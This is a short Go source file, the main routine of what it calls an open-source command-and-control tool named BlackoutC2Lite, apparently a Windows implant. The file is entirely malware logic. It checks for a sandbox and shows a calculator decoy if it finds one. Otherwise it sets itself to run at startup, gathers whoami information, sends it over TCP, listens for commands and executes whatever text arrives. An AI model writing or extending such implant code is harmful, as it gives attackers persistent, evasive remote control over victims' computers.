package main

import (
	"BlackoutC2Lite.windows/Core/Transports/tcp"
	"BlackoutC2Lite.windows/Modules/Execution/Whoami"
	"BlackoutC2Lite.windows/Modules/persistence"
	"BlackoutC2Lite.windows/Modules/Execution"
	"BlackoutC2Lite.windows/Modules/Stealth/AntiSandbox"

	"fmt"
)

func main() {
	fmt.Println("hi this is open source c2 tool. this is a test.")
	if AntiSandbox.Checksandbox() {
		// yes its little evil .
		fmt.Println("oh...")
		AntiSandbox.Calulator()
	} else {
		persistence.EnableStartup()
	
		Whoami.Whoami()
		tcp.TcpSend()
		tcp.ConnectAndListen()
		// yes  ı know ı realy bad write
		commandsinputs := tcp.GetLastMessage().Text
		execution.CommandRunApp(commandsinputs)

		

	
	}
}